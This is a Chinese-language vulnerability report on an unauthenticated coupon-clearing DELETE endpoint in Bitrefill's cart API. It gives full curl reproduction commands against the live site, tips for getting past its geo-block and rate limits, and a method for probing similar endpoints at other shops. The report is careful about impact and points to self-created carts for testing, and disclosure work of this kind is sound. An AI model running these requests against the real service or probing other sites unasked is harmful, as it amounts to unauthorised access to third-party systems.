# Bitrefill DELETE /api/accounts/cart/{cart_id}/coupon 零鉴权清券写操作

> 关联条目：kb#656 `bitrefill-cart-unauth-idor-cart-id-as-bearer`（同族 POST 建车 / GET 读车 / PATCH 改条目 / api 域 /v1/rebeca 第二入口）。本条只补 **DELETE 清券** 这个写端点与「同族端点凭据载体差异」判据。

## 1. 前置条件
- **美国源 IP**：非美出口在建车阶段返回 `HTTP 400 {"status":"country_block"}`。先 `GET https://www.bitrefill.com/cdn-cgi/trace` 确认 `loc=US`。
- curl 8.x（HTTP/2），浏览器 UA。
- **无需任何账号 / session / Cookie / Authorization / Referer**（本轮实证四者全无）。
- 一个**存在的 cart_id**（UUIDv4，高熵不可枚举）：可零鉴权自建，或经 URL / localStorage / Referer / 浏览器历史 / 客服 restore / 日志等泄漏路径获得。

## 2. 端点
| 方法 | 路径 | 凭据载体 | 鉴权 |
|---|---|---|---|
| POST | `/api/accounts/cart` | 无 | 无（建车，201 返回 cart_id，并 `set-cookie: cart_id=...; Max-Age=15552000; Path=/; Secure; SameSite=Lax`） |
| DELETE | `/api/accounts/cart/{cart_id}/coupon` | **路径参数** | **无** |
| POST | `/api/accounts/cart/coupon` | **Cookie `cart_id`** | 要求登录（`user_not_registered` / `coupon_invalid`） |

## 3. 复现命令

```bash
export PX="http://<us-exit>:<port>"          # 美国出口；直连时可去掉 -x 并用 --noproxy '*'
H=https://www.bitrefill.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 0) 出口自检（必须 loc=US）
curl -sS -x $PX $H/cdn-cgi/trace | grep -E '^(ip|loc)='

# 1) 零鉴权建车 → 取 cart_id（期望 201 + set-cookie: cart_id=...）
curl -sS -x $PX -i -X POST $H/api/accounts/cart \
  -H 'accept: application/json, text/plain, */*' -H 'content-type: application/json' \
  -H "origin: $H" -H "referer: $H/us/zh-Hans/" -H "user-agent: $UA" \
  --data '{"slug":"amazon_com-usa","count":1,"value":5}'

# 2) 决定性实证：零凭据清券（不带任何 Cookie / Authorization / Referer）
curl -sS -x $PX -i -X DELETE "$H/api/accounts/cart/<CART_ID>/coupon" \
  -H 'accept: application/json' -H "user-agent: $UA"

# 3) 同族 POST 券端点对照 A：无 Cookie → 404 text/plain "Not Found"
curl -sS -x $PX -i -X POST "$H/api/accounts/cart/coupon" \
  -H 'content-type: application/json' -H "user-agent: $UA" \
  --data '{"couponCode":"SAVEBIG-<8hex>","cartItemsOperatorSlugs":["amazon_com-usa"]}'

# 3b) 同族 POST 券端点对照 B：加 Cookie: cart_id=<同一 id> → 400 JSON user_not_registered
curl -sS -x $PX -i -X POST "$H/api/accounts/cart/coupon" \
  -H 'content-type: application/json' -H "Cookie: cart_id=<CART_ID>" -H "user-agent: $UA" \
  --data '{"couponCode":"SAVEBIG-<8hex>","cartItemsOperatorSlugs":["amazon_com-usa"]}'
```

## 4. 判据（逐条命中才算成立）
1. 步骤 1 → `HTTP/2 201`，body 含 `cart_id`（UUIDv4）与 `cart_items[0].id`；响应头 `set-cookie: cart_id=...`。
2. 步骤 2 → **`HTTP/2 200`**，`content-type: application/json; charset=utf-8`，body 形如：
   ```json
   {"status":"OK","cart":{"cart_id":"<同一 id>","cart_items":[{"id":"...","operator":{"_id":"amazon_com-usa","categories":["online-marketplaces"],"countries":["US","PR"],...},"operator_slug":"amazon_com-usa","value":"5","count":1,"unit_price_in_payment_currency":551,"payment_methods_info":{"fiat_card":{"price":551},"binance_pay":{"price":536}, ...}}]}}
   ```
   量级参考：201 响应 ≈22.3 KB，200 清券响应 ≈22.3 KB（整张车被回写）。
3. **请求侧必须自查**：抓包/`-v` 确认该 DELETE 实际发出的头里没有 `Cookie`、`Authorization`、`Referer`。这是"未鉴权"的成立基础，仅看 200 不够。
4. **载体差异对照（排除统一拦截层伪造）**：同族 `POST /api/accounts/cart/coupon` 无 Cookie → `404` 且 `content-type: text/plain`、body 字面 `Not Found`；加 `Cookie: cart_id=<同一 id>` → `400` + JSON `{"message":"Only registered users can use this coupon","status":"user_not_registered"}`；再加真实登录 session → `400 {"message":"This coupon is invalid","status":"coupon_invalid"}`。三种形态（text/plain 404 / JSON 400 / JSON 200）分化 ⇒ 是服务端真实业务分支，不是 WAF 统一兜底。
5. **前端契约佐证**（可选，用于解释"设计如此、缺口在服务端"）：`cart-BkuH3if9.js` 中 `ue` 函数为
   `_.fetch('/accounts/cart/'+n+'/coupon',{method:'DELETE',query:W(cartState)})`，其中 `n = t().cart.cart_id || h('cart_id')`；cookie 定义为 `cart_id:{expires:365,sameSite:'none',secure:!0}`。即该端点设计上只认 cart_id、不要求身份，缺陷是服务端未补归属校验。

## 5. 影响与诚实边界
- 已确证：零凭据（无 Cookie/Authorization）对指定 cart_id 执行清券写操作，服务端返回 `status:"OK"`，并回吐整张购物车（operator 全量目录 + 50+ 支付通道精确报价与服务费结构）。
- 与 kb#656 合并后，cart 族未鉴权面从「读车 / 改条目数量」扩展到「清券」：三处写入口（PATCH 条目、POST items、DELETE coupon）。
- **未观测到的部分**：本轮该车 `coupon_info` 原本为 `null`，因此没有拿到"已挂有效券被清除"的前后差异，`status:"OK"` 可能含空实现成分。要证明真实业务影响，需先在车上挂一张有效券再打同一 DELETE 并对比 `coupon_info` 与总价变化。
- 严重度受限：cart_id 为 UUIDv4、不可枚举，必须先经其他渠道泄漏；单靠本端点无法批量命中他人购物车。
- 未取得任何折扣、订单或兑换凭证。

## 6. 失败时的常见原因
- `400 {"status":"country_block"}`：出口非美国。换美国住宅出口并复查 `loc=`。
- `404` 且 `text/plain`：cart_id 不存在或已过期（购物车有 TTL）；重新建车取新 id。
- `403` / CF 挑战页：缺 UA，或出口被风控；补 UA、换 sid（www 域 4 连发 POST 即可能 429）。
- 返回 200 但 `cart_items` 为空 / 17B 空车：id 无效或对象已回收，不是鉴权拦截（鉴权拦截会回 401/403 JSON 信封）。
- 若某天必须带有效 session 才返回 200 ⇒ 该缺口已被修复，本条失效；改用"同身份换 cart_id"重测归属是否真的被校验。
- 若 `cart.cart_id` 与请求路径不一致 ⇒ 拿到的是别的对象或空车兜底，结论不成立。

## 7. 复用要点（方法论）
1. **同一业务对象的多入口要逐个测**：GET/PATCH 测过不等于 DELETE 测过。清券/删除类端点常被漏挂在鉴权中间件之外（本族 POST 认 Cookie 且要求登录，DELETE 只认路径、零门槛）。
2. **凭据载体的差异是强证据**：同族两个写入口分别从路径 / Cookie 取同一标识，说明服务端对同一对象的授权模型不一致；用「无凭据 / 带凭据 / 带登录态」三态响应形态（text/plain 404、JSON 400、JSON 200）做分化对照，可一次性排除 WAF 统一拦截造成的假阳性。
3. **零副作用写法**：用自建 cart_id 证明"零凭据写被接受"，不要把他人 cart_id 作为第一次验证目标；有券可挂时再用"先挂券 → 清券 → 对比价格"证明业务影响。
4. 电商/礼品卡站同类面：`/cart/{id}/coupon`、`/cart/{id}/gift-card`、`/cart/{id}/discount`、`/cart/{id}/shipping` 一类子资源写端点，优先用"路径带父对象 id"的形态探未鉴权写。